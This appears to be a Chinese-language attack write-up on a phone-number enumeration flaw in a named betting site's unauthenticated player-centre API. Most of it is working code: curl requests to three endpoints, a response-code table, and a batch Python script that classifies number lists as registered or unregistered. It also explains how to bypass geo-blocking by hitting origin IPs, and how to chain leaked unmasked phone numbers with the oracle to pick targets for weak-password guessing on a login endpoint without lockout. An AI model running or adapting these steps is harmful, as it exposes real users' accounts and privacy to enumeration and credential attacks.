# bangbet / casino-api 玩家中心：手机号存在性枚举 oracle

## 0. 前置条件
- 入口：`https://casino-api.bangbet.com/api/center/checkUsername`（POST，JSON）
- 同语义的第二/第三入口：`/api/center/login`、`/api/center/findPassword`
- **零凭据**：不需要 Cookie / Authorization / token / 时间戳签名头，也没有验证码（checkCode 只在注册/找回流程里被调，本 oracle 不经过它）
- 号码格式：`<国家码><本地号>`，不带 `+`，本例 `country=ke` → `254XXXXXXXXX`。
  带前导 0 的本地格式（如 `0700000001`）会被网关判非法 → `result=104 "Illegal operation 104."`，这是**格式错误**，不要当成"未注册"统计。
- 网络：casino-api 有两条边——AWS Global Accelerator/ALB（75.2.6.166 / 99.83.202.223，按 Host 复用 vhost）和 CloudFront（公网侧有地域封禁，非目标地区会 403）。两条边都能打通本接口；本机装了系统代理时必须加 `--noproxy '*'`，否到的是代理页，body 不是 JSON，会误判。

## 1. 判据表（HTTP 恒 200，只看 body 里的 result / info）

| result | info（原文） | 含义 |
|---|---|---|
| `1006` | `The moblie number has already been regsitered.` | **已注册**（注意官方拼写错误 moblie/regsitered，可当指纹） |
| `1005` | `Phone number not registered.` | **未注册** |
| `1001` | `The password is incorrect. Please try again.` | 来自 `/api/center/login`：号码**已注册**（密码错） |
| `1005` | `Phone number not registered.` | 来自 `/api/center/login`：号码**未注册** |
| `104`  | `Illegal operation 104.` | 号码格式非法（先修格式再看结论） |

辅助判据：响应体积稳定可分，`checkUsername` 的 1005 约 93B，1006 约 111B，可用来做批量脚本的二次校验。

## 2. 最小复现（curl）

```bash
H=https://casino-api.bangbet.com

# 2.1 阴性对照：随便编一个 254 开头号码（应为 1005）
curl -sk --noproxy '*' -X POST "$H/api/center/checkUsername" \
  -H 'Content-Type: application/json' \
  -d '{"account":"254711122233","country":"ke"}'
# {"result":1005,"info":"Phone number not registered.","data":null,"arrs":null,"success":false}

# 2.2 阳性：一个确定已注册的号码（应为 1006）
curl -sk --noproxy '*' -X POST "$H/api/center/checkUsername" \
  -H 'Content-Type: application/json' \
  -d '{"account":"254000005013","country":"ke"}'
# {"result":1006,"info":"The moblie number has already been regsitered.","data":null,"arrs":null,"success":false}

# 2.3 格式错误对照（应为 104，说明 104≠未注册）
curl -sk --noproxy '*' -X POST "$H/api/center/checkUsername" \
  -H 'Content-Type: application/json' \
  -d '{"account":"0700000001","country":"ke"}'
# {"result":104,"info":"Illegal operation 104.",...}
```

## 3. 第二处 oracle：login 接口（可用来交叉复核）

```bash
# 未注册号码 → 1005
curl -sk --noproxy '*' -X POST "$H/api/center/login" \
  -H 'Content-Type: application/json' \
  -d '{"account":"254711122233","device":{"udid":"7f3a11..."},"password":"Abcd1234","platform":3,"channel":"","loginChannel":""}'
# {"result":1005,"info":"Phone number not registered.",...}

# 已注册号码 + 错密码 → 1001（注意：这里是"密码错"而不是"号码不存在"，足以证明账号存在）
curl -sk --noproxy '*' -X POST "$H/api/center/login" \
  -H 'Content-Type: application/json' \
  -d '{"account":"254101928899","device":{"udid":"7f3a11..."},"password":"Abcd1234","platform":3}'
# {"result":1001,"info":"The password is incorrect. Please try again.",...}
```

`/api/center/findPassword` 复用同一套 `1005 / 1001` 语义，是第三处独立判定点；三个接口可互为对照，避免单一接口被临时限流时误判。

## 4. 批量脚本（零凭据，trust_env=False 等价 --noproxy）

```python
#!/usr/bin/env python3
# python3 enum.py https://casino-api.bangbet.com ke numbers.txt
import sys, time, requests

BASE    = sys.argv[1] if len(sys.argv) > 1 else "https://casino-api.bangbet.com"
COUNTRY = sys.argv[2] if len(sys.argv) > 2 else "ke"
PATH    = sys.argv[3] if len(sys.argv) > 3 else "numbers.txt"

S = requests.Session()
S.trust_env = False                     # 忽略系统代理，等价 curl --noproxy '*'
S.headers.update({
    "Content-Type": "application/json",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
})

VERDICT = {1006: "REGISTERED", 1005: "NOT_REGISTERED", 104: "BAD_FORMAT"}

def probe(n, path="/api/center/checkUsername"):
    r = S.post(BASE + path, json={"account": n, "country": COUNTRY}, timeout=10)
    try:
        j = r.json()
    except Exception:
        return n, None, "NON_JSON", r.status_code, r.text[:80].replace("\n", " ")
    return n, j.get("result"), VERDICT.get(j.get("result"), "UNKNOWN"), r.status_code, j.get("info")

for line in open(PATH):
    n = line.strip()
    if not n:
        continue
    n, res, verdict, code, info = probe(n)
    print(f"{n}\t{res}\t{verdict}\t{code}\t{info}", flush=True)
    time.sleep(0.3)      # 实测无频控，0.3s 只是礼貌值；可压到 0
```

复核（把结果里与 checkUsername 不一致的行挑出来）：

```python
def recheck(n):
    return probe(n, "/api/center/login")   # 1001=已注册, 1005=未注册
```

## 5. 频率与限制
- 同 IP 连发 16 次 `checkUsername` + 16 次 `checkCode`：全部 HTTP 200，**无 429、无账号锁定、无验证码挑战**。
- 未观察到任何软封禁；批量化时把并发控制在个位数、间隔 0.3–1s，避免整套业务 IP 被 CloudFront 侧风控顺带拉黑。

## 6. 与其它泄露面的联动（提升危害）
`bet-api.<brand>.com` 的推荐/榜单接口未鉴权直接返回真实用户**未打码手机号**（见 kb id=1551）。把那份号码清单灌进本 oracle，即可把"手机号清单"收敛成"确认有效的会员账号清单"，配合 login 接口的 1001/1005 差异还能顺带筛出"存在但密码弱"的目标，供弱口令尝试（该登录接口本身也无失败锁定）。

## 7. 常见失败原因
1. **拿到代理页 / HTML**：没加 `--noproxy '*'`，或 requests 没设 `trust_env=False`。
2. **全量 403 / CloudFront 地域拦截页**：打的是 CDN 边，改打 GA/ALB（75.2.6.166 / 99.83.202.223）并保持 `Host: casino-api.bangbet.com`，或用 `--resolve`。
3. **全部 104**：号码格式错（带了 `+`、带了前导 0、位数不足），换成 `254` + 9 位本地号。
4. **把 1001 当成"号码不存在"**：1001 是"密码错"，恰恰说明账号存在；这是最容易踩的反向误判。
5. **同一号码前后结论不一致**：检查是否有人用该号码在测试窗口内真注册过（注册会改变 oracle 结果），改用未触碰过的新号段做阴性对照。